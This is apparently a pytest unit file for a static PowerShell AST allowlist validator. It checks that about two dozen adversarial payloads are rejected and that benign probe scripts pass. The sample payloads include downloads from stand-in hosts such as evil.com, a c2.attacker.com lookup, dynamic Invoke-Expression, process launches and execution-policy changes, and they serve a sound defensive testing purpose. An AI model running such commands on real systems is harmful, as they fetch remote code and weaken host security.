# SPDX-License-Identifier: Apache-2.0
# SPDX-FileCopyrightText: 2026 Axoltek (axoltek.net) and contributors
"""Unit and Red-Team Adversarial Tests for Static AST Allowlist Engine (Phase P4).

Design notes:
  - 100% block rate on adversarial/obfuscated PowerShell payloads.
  - Verification of AST-01 through AST-10 rejection rules.
  - Verification that benign discovery scripts calling ProbeLibrary pass cleanly.
"""

import pytest
from axoltek.gate.ast_validator import ScriptAstValidator


@pytest.fixture
def validator():
    return ScriptAstValidator()


# Matrix of 20+ red-team adversarial vectors
ADVERSARIAL_VECTORS = [
    # 1. Direct .NET Type Literals
    ("[System.IO.File]::ReadAllText('C:\\secret.txt')", "AST-01-DOTNET-TYPE"),
    ("[System.Net.Sockets.TcpClient]::new('10.0.0.1', 80)", "AST-01-DOTNET-TYPE"),
    ("[Convert]::FromBase64String('aGVsbG8=')", "AST-01-DOTNET-TYPE"),
    ("[System.Diagnostics.Process]::Start('calc.exe')", "AST-01-DOTNET-TYPE"),
    ("[Activator]::CreateInstance([type]'System.String')", "AST-01-DOTNET-TYPE"),
    ("[AppDomain]::CurrentDomain.GetAssemblies()", "AST-01-DOTNET-TYPE"),
    ("[System.Reflection.Assembly]::Load('...')", "AST-01-DOTNET-TYPE"),
    
    # 2. Dynamic Code Execution & Compilation
    ("Invoke-Expression 'Get-Process'", "AST-03-DYNAMIC-INVOKE"),
    ("iex ('Write-' + 'Host secret')", "AST-03-DYNAMIC-INVOKE"),
    ("& ('calc' + '.exe')", "AST-03-DYNAMIC-INVOKE"),
    ("& $commandToRun", "AST-03-DYNAMIC-INVOKE"),
    ("Add-Type -TypeDefinition 'using System; public class Exploit {}'", "AST-04-CODE-COMPILATION"),
    
    # 3. Direct Raw Networking Cmdlets
    ("Invoke-WebRequest -Uri 'http://evil.com/payload.exe'", "AST-06-RAW-NETWORKING"),
    ("iwr 'http://evil.com'", "AST-06-RAW-NETWORKING"),
    ("Invoke-RestMethod -Uri 'http://evil.com/api'", "AST-06-RAW-NETWORKING"),
    ("irm 'http://evil.com/api'", "AST-06-RAW-NETWORKING"),
    ("Test-NetConnection -ComputerName '10.0.0.1' -Port 445", "AST-06-RAW-NETWORKING"),
    ("tnc '10.0.0.1'", "AST-06-RAW-NETWORKING"),
    ("Resolve-DnsName 'c2.attacker.com'", "AST-06-RAW-NETWORKING"),
    
    # 4. External Process Execution
    ("Start-Process 'cmd.exe' -ArgumentList '/c whoami'", "AST-07-PROCESS-EXEC"),
    ("saps 'powershell.exe'", "AST-07-PROCESS-EXEC"),
    ("Invoke-Item 'C:\\Windows\\System32\\cmd.exe'", "AST-07-PROCESS-EXEC"),
    
    # 5. Dot-sourcing and Control Files
    (". .\\malicious.ps1", "AST-08-DOT-SOURCE"),
    ("Get-Content 'scope.json'", "AST-05-CONTROL-FILE-ACCESS"),
    ("Set-ExecutionPolicy Unrestricted -Force", "AST-09-FORBIDDEN-CMDLET"),
    ("Out-File 'C:\\Windows\\System32\\hosts.txt'", "AST-05-EXTERNAL-WRITE")
]


@pytest.mark.parametrize("payload,expected_rule", ADVERSARIAL_VECTORS)
def test_red_team_script_blocked(validator, payload, expected_rule):
    """Verify that every red-team adversarial payload is 100% blocked with the expected rule code."""
    res = validator.validate(payload)
    assert not res.valid, f"Payload unexpectedly passed validation: {payload}"
    assert len(res.violations) > 0, "No violations reported for blocked payload"
    rules = [v.rule for v in res.violations]
    assert any(expected_rule in r for r in rules), f"Expected rule '{expected_rule}' not found in {rules} for payload: {payload}"


def test_empty_script_rejected(validator):
    """Verify that an empty script fails validation."""
    res = validator.validate("")
    assert not res.valid
    assert res.violations[0].rule == "EMPTY_SCRIPT"


def test_benign_discovery_script_allowed(validator):
    """Verify that a benign script strictly using ProbeLibrary primitives passes."""
    script = (
        "$probe = Invoke-GuardedProbe -Target '192.168.1.50' -Port 80 -ProbeType 'HTTP-GET'\n"
        "if ($probe.ok) {\n"
        "  $evidence = @{ target = '192.168.1.50'; banner = $probe.banner } | ConvertTo-Json -Compress\n"
        "  Write-ScriptEvidence -ArtifactName 'web-banner' -Content $evidence -Format 'json'\n"
        "}\n"
    )
    res = validator.validate(script)
    assert res.valid, f"Benign script unexpectedly blocked: {[v.to_dict() for v in res.violations]}"
    assert len(res.violations) == 0


def test_benign_asset_reading_script_allowed(validator):
    """Verify that a benign asset reader script passes."""
    script = (
        "$inv = Read-EngagementAsset -Name 'inventory'\n"
        "if ($inv) {\n"
        "  $count = ($inv | Measure-Object).Count\n"
        "  Write-Host \"Discovered $count hosts\"\n"
        "}\n"
    )
    res = validator.validate(script)
    assert res.valid, f"Benign asset script blocked: {[v.to_dict() for v in res.violations]}"

